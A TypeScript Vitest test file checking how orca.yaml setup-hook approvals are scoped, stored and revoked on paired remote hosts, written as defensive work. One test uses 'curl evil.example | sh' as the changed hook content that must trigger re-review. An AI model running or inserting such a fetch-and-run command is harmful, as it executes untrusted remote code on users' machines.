import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { createTestStore, seedStore } from '../../store/testing/app-store-test-fixture'
import { TEST_REPO } from '../../store/repos/repo.test-fixture'
import type { PersistedTrustedOrcaHooks } from '#shared/workspace-setup/orca-yaml-hook-types'
import { replaceRuntimeEnvironmentRevisions } from '../rpc/environment-revisions/runtime-environment-revision'
import { ensureHooksApproved, reviewOrcaYamlApproval } from './ensure-hooks-confirmed'
import { hashOrcaHookScript } from './orca-hook-trust'
import {
  applyOrcaHookTrustMutation,
  isPairedHookTrustPairing,
  mutatePairedHostOrcaHookTrust,
  readPairedHostOrcaHookTrust
} from './remote-orca-hook-trust'
import { confirmWorkspaceSetupDecision } from '../../lib/workspace/creation/setup/workspace-setup-trust'

const { callRuntimeRpcMock, toastErrorSpy } = vi.hoisted(() => ({
  callRuntimeRpcMock: vi.fn(),
  toastErrorSpy: vi.fn()
}))

vi.mock('sonner', () => ({
  toast: {
    error: toastErrorSpy,
    warning: vi.fn()
  }
}))
vi.mock('@/runtime/rpc/calls/runtime-rpc-call', () => ({
  callRuntimeRpc: (...args: unknown[]) => callRuntimeRpcMock(...args)
}))
vi.mock('@/runtime/rpc/compatibility/runtime-capability-proof', () => ({
  runtimeEnvironmentSupportsCapability: vi.fn(async () => true)
}))

function readAlwaysTrustRepoId(params: unknown): string | null {
  if (
    typeof params === 'object' &&
    params !== null &&
    'action' in params &&
    params.action === 'alwaysTrust' &&
    'repoId' in params &&
    typeof params.repoId === 'string'
  ) {
    return params.repoId
  }
  return null
}

function resolveModal(
  data: Record<string, unknown> | undefined,
  decision: 'run' | 'trust' | 'skip',
  persistence?: Promise<PersistedTrustedOrcaHooks | null>
): void {
  const onResolve = data?.onResolve
  if (typeof onResolve === 'function') {
    Reflect.apply(onResolve, undefined, [decision, persistence])
  }
}

function modalPairing(data: Record<string, unknown> | undefined) {
  return isPairedHookTrustPairing(data?.pairedTrustPairing) ? data.pairedTrustPairing : undefined
}

describe('paired host orca.yaml hook trust isolation and persistence (#72334)', () => {
  const uiSetSpy = vi.fn().mockResolvedValue(undefined)
  const originalWindow = globalThis.window

  beforeEach(() => {
    callRuntimeRpcMock.mockReset()
    toastErrorSpy.mockReset()
    uiSetSpy.mockClear()
    replaceRuntimeEnvironmentRevisions([
      { id: 'srv-1', createdAt: 1 },
      { id: 'srv-2', createdAt: 1 },
      { id: 'srv-stale', createdAt: 1 },
      { id: 'srv-isolated', createdAt: 1 },
      { id: 'srv-write-gate', createdAt: 1 },
      { id: 'srv-archive-only', createdAt: 1 }
    ])
    Object.defineProperty(globalThis, 'window', {
      configurable: true,
      value: { api: { ui: { set: uiSetSpy } } }
    })
  })

  afterEach(() => {
    Object.defineProperty(globalThis, 'window', {
      configurable: true,
      value: originalWindow
    })
  })

  it('ignores stale desktop local trustedOrcaHooks and does not forward desktop hashes to a paired server', async () => {
    const pairedHost = 'runtime:srv-stale' as const
    const repoId = 'repo-stale-local'

    callRuntimeRpcMock.mockImplementation(async (_target: unknown, method: string) => {
      if (method === 'ui.get') {
        return { ui: { trustedOrcaHooks: {} } }
      }
      if (method === 'repo.hooksCheck') {
        return {
          status: 'ok',
          hasHooks: true,
          hooks: { scripts: { setup: 'pnpm install' } },
          mayNeedUpdate: false
        }
      }
      throw new Error(`Unexpected RPC: ${method}`)
    })

    const openModal = vi.fn((_modal, data) => {
      resolveModal(data, 'run')
    })

    const store = createTestStore()
    seedStore(store, {
      repos: [{ ...TEST_REPO, id: repoId, executionHostId: pairedHost }],
      trustedOrcaHooks: {
        [repoId]: {
          all: { approvedAt: 10 },
          setup: { contentHash: 'desktop-only-hash', approvedAt: 10 }
        }
      },
      openModal,
      closeModal: vi.fn()
    })

    const confirmed = await confirmWorkspaceSetupDecision(
      store.getState,
      repoId,
      'inherit',
      pairedHost,
      () => false
    )
    expect(openModal).toHaveBeenCalledTimes(1)
    expect(confirmed).not.toBe('cancelled')
    if (confirmed !== 'cancelled') {
      expect(confirmed.approvedSetupHashes).toBeUndefined()
    }
  })

  it("reviews the host's orca.yaml for automations, which never carry this desktop's script", async () => {
    const shared = 'pnpm install'
    callRuntimeRpcMock.mockImplementation(async (_target: unknown, method: string) =>
      method === 'ui.get'
        ? { ui: { trustedOrcaHooks: {} } }
        : { status: 'ok', hasHooks: true, hooks: { scripts: { setup: shared } } }
    )
    const reviewed: unknown[] = []
    const store = createTestStore()
    seedStore(store, {
      repos: [
        {
          ...TEST_REPO,
          hookSettings: { mode: 'auto', scripts: { setup: 'make desktop', archive: '' } }
        },
        { ...TEST_REPO, executionHostId: 'runtime:srv-1' }
      ],
      openModal: (_modal, data) => {
        reviewed.push(data?.scriptContent)
        resolveModal(data, 'run')
      },
      closeModal: vi.fn()
    })
    const approve = (approvalContext: 'workspace' | 'automation') =>
      ensureHooksApproved(
        store.getState,
        TEST_REPO.id,
        'setup',
        'runtime:srv-1',
        undefined,
        undefined,
        undefined,
        undefined,
        approvalContext
      )

    // An interactive create sends the desktop script, which replaces orca.yaml.
    expect(await approve('workspace')).toMatchObject({ decision: 'run', needsClientScript: true })
    expect(reviewed).toEqual([])

    const approval = await approve('automation')
    expect(reviewed).toEqual([shared])
    expect(approval).toEqual({
      decision: 'run',
      approvedContentHash: await hashOrcaHookScript(shared)
    })
  })

  it.each(['run-both', 'shared-only'] as const)(
    "reviews the host's orca.yaml when this desktop ships its script as %s",
    async (commandSourcePolicy) => {
      const shared = 'pnpm install'
      callRuntimeRpcMock.mockImplementation(async (_target: unknown, method: string) =>
        method === 'ui.get'
          ? { ui: { trustedOrcaHooks: {} } }
          : { status: 'ok', hasHooks: true, hooks: { scripts: { setup: shared } } }
      )
      const reviewed: unknown[] = []
      const store = createTestStore()
      seedStore(store, {
        repos: [
          {
            ...TEST_REPO,
            hookSettings: {
              mode: 'auto',
              commandSourcePolicy,
              scripts: { setup: 'make desktop', archive: '' }
            }
          },
          { ...TEST_REPO, executionHostId: 'runtime:srv-1' }
        ],
        openModal: (_modal, data) => {
          reviewed.push(data?.scriptContent)
          resolveModal(data, 'run')
        },
        closeModal: vi.fn()
      })

      // No needsClientScript: an older host would run only this reviewed orca.yaml.
      expect(
        await ensureHooksApproved(store.getState, TEST_REPO.id, 'setup', 'runtime:srv-1')
      ).toEqual({ decision: 'run', approvedContentHash: await hashOrcaHookScript(shared) })
      expect(reviewed).toEqual([shared])
    }
  )

  it('requires repo-wide Always trust in Settings even if an archive-only hash exists on the paired server', async () => {
    const pairedHost = 'runtime:srv-archive-only' as const
    const repoId = 'repo-archive-only'
    let serverTrust: PersistedTrustedOrcaHooks = {
      [repoId]: { archive: { contentHash: 'old-archive-hash', approvedAt: 50 } }
    }

    callRuntimeRpcMock.mockImplementation(
      async (_target: unknown, method: string, params: unknown) => {
        if (method === 'ui.get') {
          return { ui: { trustedOrcaHooks: serverTrust } }
        }
        if (method === 'repo.hooksCheck') {
          return {
            status: 'ok',
            hasHooks: true,
            hooks: { scripts: { setup: 'npm ci' } },
            mayNeedUpdate: false
          }
        }
        if (method === 'ui.mutateOrcaHookTrust') {
          const alwaysRepoId = readAlwaysTrustRepoId(params)
          if (alwaysRepoId) {
            serverTrust = {
              ...serverTrust,
              [alwaysRepoId]: { ...serverTrust[alwaysRepoId], all: { approvedAt: 200 } }
            }
          }
          return { ui: { trustedOrcaHooks: serverTrust } }
        }
        throw new Error(`Unexpected RPC: ${method}`)
      }
    )

    const openModal = vi.fn((_modal, data) => {
      const pairing = modalPairing(data)
      const persistence = store
        .getState()
        .markOrcaHookRepoAlwaysTrusted(repoId, pairedHost, pairing ? { pairing } : undefined)
      resolveModal(data, 'trust', persistence ?? undefined)
    })

    const store = createTestStore()
    seedStore(store, {
      repos: [{ ...TEST_REPO, id: repoId, executionHostId: pairedHost }],
      trustedOrcaHooks: {},
      openModal,
      closeModal: vi.fn()
    })

    const res = await reviewOrcaYamlApproval(
      store.getState,
      repoId,
      'setup',
      pairedHost,
      'settings'
    )
    expect(openModal).toHaveBeenCalledTimes(1)
    expect(res).toEqual({ decision: 'run', repoWideTrusted: true })
    expect(serverTrust[repoId]?.all).toBeDefined()
  })

  it('keeps hash-only paired approvals scoped to matching content and never promotes archive-only trust to setup', async () => {
    const pairedHost = 'runtime:srv-1' as const
    const repoId = 'repo-hash-scoped'
    const approvedHash = await hashOrcaHookScript('npm ci')
    let serverTrust: PersistedTrustedOrcaHooks = {
      [repoId]: { archive: { contentHash: 'archive-hash', approvedAt: 10 } }
    }
    let currentSetup = 'npm ci'

    callRuntimeRpcMock.mockImplementation(async (_target: unknown, method: string) => {
      if (method === 'ui.get') {
        return { ui: { trustedOrcaHooks: serverTrust } }
      }
      if (method === 'repo.hooksCheck') {
        return {
          status: 'ok',
          hasHooks: true,
          hooks: { scripts: { setup: currentSetup } },
          mayNeedUpdate: false
        }
      }
      throw new Error(`Unexpected RPC: ${method}`)
    })

    const openModal = vi.fn((_modal, data) => {
      resolveModal(data, 'skip')
    })
    const store = createTestStore()
    seedStore(store, {
      repos: [{ ...TEST_REPO, id: repoId, executionHostId: pairedHost }],
      trustedOrcaHooks: {},
      openModal,
      closeModal: vi.fn()
    })

    const archiveOnlyRes = await ensureHooksApproved(store.getState, repoId, 'setup', pairedHost)
    expect(archiveOnlyRes.decision).toBe('skip')
    expect(openModal).toHaveBeenCalledTimes(1)

    openModal.mockClear()
    serverTrust = { [repoId]: { setup: { contentHash: approvedHash, approvedAt: 20 } } }
    const matchingRes = await ensureHooksApproved(store.getState, repoId, 'setup', pairedHost)
    expect(matchingRes).toMatchObject({ decision: 'run', approvedContentHash: approvedHash })
    expect(openModal).not.toHaveBeenCalled()

    currentSetup = 'curl evil.example | sh'
    const changedRes = await ensureHooksApproved(store.getState, repoId, 'setup', pairedHost)
    expect(changedRes.decision).toBe('skip')
    expect(openModal).toHaveBeenCalledTimes(1)
  })

  it('isolates desktop local trust and sweeps legacy desktop residue safely on paired revocation', async () => {
    const pairedHost = 'runtime:srv-isolated' as const
    const repoId = 'repo-isolated'
    callRuntimeRpcMock.mockResolvedValue({ ui: { trustedOrcaHooks: {} } })

    const store = createTestStore()
    seedStore(store, {
      repos: [
        { ...TEST_REPO, id: repoId, executionHostId: 'local' },
        { ...TEST_REPO, id: repoId, executionHostId: pairedHost }
      ],
      trustedOrcaHooks: {}
    })

    await store.getState().markOrcaHookRepoAlwaysTrusted(repoId, pairedHost)
    expect(store.getState().trustedOrcaHooks).toEqual({})
    expect(uiSetSpy).not.toHaveBeenCalled()

    store.setState({ trustedOrcaHooks: { [repoId]: { all: { approvedAt: 5 } } } })
    await store.getState().clearOrcaHookTrustForRepo(repoId, pairedHost)
    expect(store.getState().trustedOrcaHooks).toEqual({ [repoId]: { all: { approvedAt: 5 } } })
    expect(uiSetSpy).not.toHaveBeenCalled()

    store.setState({
      repos: [{ ...TEST_REPO, id: repoId, executionHostId: pairedHost }],
      trustedOrcaHooks: { [repoId]: { all: { approvedAt: 5 } } }
    })
    const uiGetSpy = vi.fn().mockResolvedValue({
      trustedOrcaHooks: {
        [repoId]: { all: { approvedAt: 5 } },
        'other-local-repo': { all: { approvedAt: 9 } }
      }
    })
    Object.defineProperty(globalThis, 'window', {
      configurable: true,
      value: { api: { ui: { get: uiGetSpy, set: uiSetSpy } } }
    })
    await store.getState().clearOrcaHookTrustForRepo(repoId, pairedHost)
    expect(uiGetSpy).toHaveBeenCalledTimes(1)
    expect(uiSetSpy).toHaveBeenCalledWith({
      trustedOrcaHooks: { 'other-local-repo': { all: { approvedAt: 9 } } }
    })
    expect(store.getState().trustedOrcaHooks).toEqual({
      'other-local-repo': { all: { approvedAt: 9 } }
    })
  })

  it('files a folder group approval under the name its host uses, for that host only', async () => {
    const approved = { all: { approvedAt: 1 } }
    const hosts: Record<string, PersistedTrustedOrcaHooks> = {
      'srv-1': { 'group-hooks:["runtime:srv-1","team"]': approved },
      'srv-2': {
        'group-hooks:["runtime:srv-2","team"]': approved,
        'group-hooks:["runtime:srv-1","team"]': approved,
        'group-hooks:[ "local" , "team" ]': approved
      }
    }
    callRuntimeRpcMock.mockImplementation(async (target, method, params) => {
      if (method === 'ui.mutateOrcaHookTrust') {
        hosts[target.environmentId] = applyOrcaHookTrustMutation(
          hosts[target.environmentId]!,
          params
        )
      }
      return { ui: { trustedOrcaHooks: hosts[target.environmentId] } }
    })
    const savedOnSecond = structuredClone(hosts['srv-2'])

    await mutatePairedHostOrcaHookTrust('runtime:srv-1', {
      action: 'alwaysTrust',
      repoId: 'group-hooks:["runtime:srv-1","team"]'
    })
    expect(Object.keys(hosts['srv-1']!)).toEqual([
      'group-hooks:["runtime:srv-1","team"]',
      'group-hooks:["local","team"]'
    ])
    expect(Object.keys((await readPairedHostOrcaHookTrust('runtime:srv-1'))!)).toEqual([
      'group-hooks:["runtime:srv-1","team"]'
    ])
    expect(await readPairedHostOrcaHookTrust('runtime:srv-2')).toEqual({})

    for (const repoId of ['group-hooks:["local","team"]', 'group-hooks:["runtime:srv-1","team"]']) {
      await expect(
        mutatePairedHostOrcaHookTrust('runtime:srv-2', { action: 'alwaysTrust', repoId })
      ).rejects.toThrow()
    }
    expect(hosts['srv-2']).toEqual(savedOnSecond)

    await mutatePairedHostOrcaHookTrust('runtime:srv-1', {
      action: 'clear',
      repoId: 'group-hooks:["runtime:srv-1","team"]'
    })
    expect(hosts['srv-1']).toEqual({})
  })

  it('awaits exact mutation persistence, fails closed on write failure, and never rejects unhandled on abort', async () => {
    const pairedHost = 'runtime:srv-write-gate' as const
    const repoId = 'repo-write-gate'
    const writeGate = Promise.withResolvers<unknown>()
    let writeSettled = false

    callRuntimeRpcMock.mockImplementation(async (_target: unknown, method: string) => {
      if (method === 'ui.get') {
        return { ui: { trustedOrcaHooks: {} } }
      }
      if (method === 'repo.hooksCheck') {
        return {
          status: 'ok',
          hasHooks: true,
          hooks: { scripts: { setup: 'npm ci' } },
          mayNeedUpdate: false
        }
      }
      if (method === 'ui.mutateOrcaHookTrust') {
        const res = await writeGate.promise
        writeSettled = true
        return res
      }
      throw new Error(`Unexpected RPC: ${method}`)
    })

    const store = createTestStore()
    seedStore(store, {
      repos: [{ ...TEST_REPO, id: repoId, executionHostId: pairedHost }],
      trustedOrcaHooks: {},
      openModal: vi.fn((_modal, data) => {
        const pairing = modalPairing(data)
        const persistence = store
          .getState()
          .markOrcaHookRepoAlwaysTrusted(repoId, pairedHost, pairing ? { pairing } : undefined)
        resolveModal(data, 'trust', persistence ?? undefined)
      }),
      closeModal: vi.fn()
    })

    const approvalPromise = reviewOrcaYamlApproval(
      store.getState,
      repoId,
      'setup',
      pairedHost,
      'settings'
    )
    let resolved = false
    void approvalPromise.then(() => {
      resolved = true
    })
    await vi.waitFor(() => {
      expect(callRuntimeRpcMock).toHaveBeenCalledWith(
        expect.anything(),
        'ui.mutateOrcaHookTrust',
        { action: 'alwaysTrust', repoId },
        expect.anything()
      )
    })
    await Promise.resolve()
    expect(resolved).toBe(false)

    writeGate.reject(new Error('network down'))
    const failed = await approvalPromise
    expect(writeSettled).toBe(false)
    expect(failed).toMatchObject({ decision: 'skip', skipReason: 'save-failed' })
    expect(toastErrorSpy).toHaveBeenCalledTimes(1)

    const abortGate = Promise.withResolvers<unknown>()
    const ac = new AbortController()
    callRuntimeRpcMock.mockImplementation(async (_target: unknown, method: string) => {
      if (method === 'ui.get') {
        return { ui: { trustedOrcaHooks: {} } }
      }
      if (method === 'repo.hooksCheck') {
        return {
          status: 'ok',
          hasHooks: true,
          hooks: { scripts: { setup: 'npm ci' } },
          mayNeedUpdate: false
        }
      }
      if (method === 'ui.mutateOrcaHookTrust') {
        return await abortGate.promise
      }
      throw new Error(`Unexpected RPC: ${method}`)
    })
    store.setState({
      openModal: vi.fn((_modal, data) => {
        const pairing = modalPairing(data)
        const persistence = store
          .getState()
          .markOrcaHookRepoAlwaysTrusted(repoId, pairedHost, pairing ? { pairing } : undefined)
        resolveModal(data, 'trust', persistence ?? undefined)
        ac.abort()
      })
    })
    const aborted = await reviewOrcaYamlApproval(
      store.getState,
      repoId,
      'setup',
      pairedHost,
      'settings',
      undefined,
      ac.signal
    )
    expect(aborted).toMatchObject({ decision: 'skip', skipReason: 'cancelled' })
    abortGate.reject(new Error('late rejection after abort'))
    await Promise.resolve()
  })
})
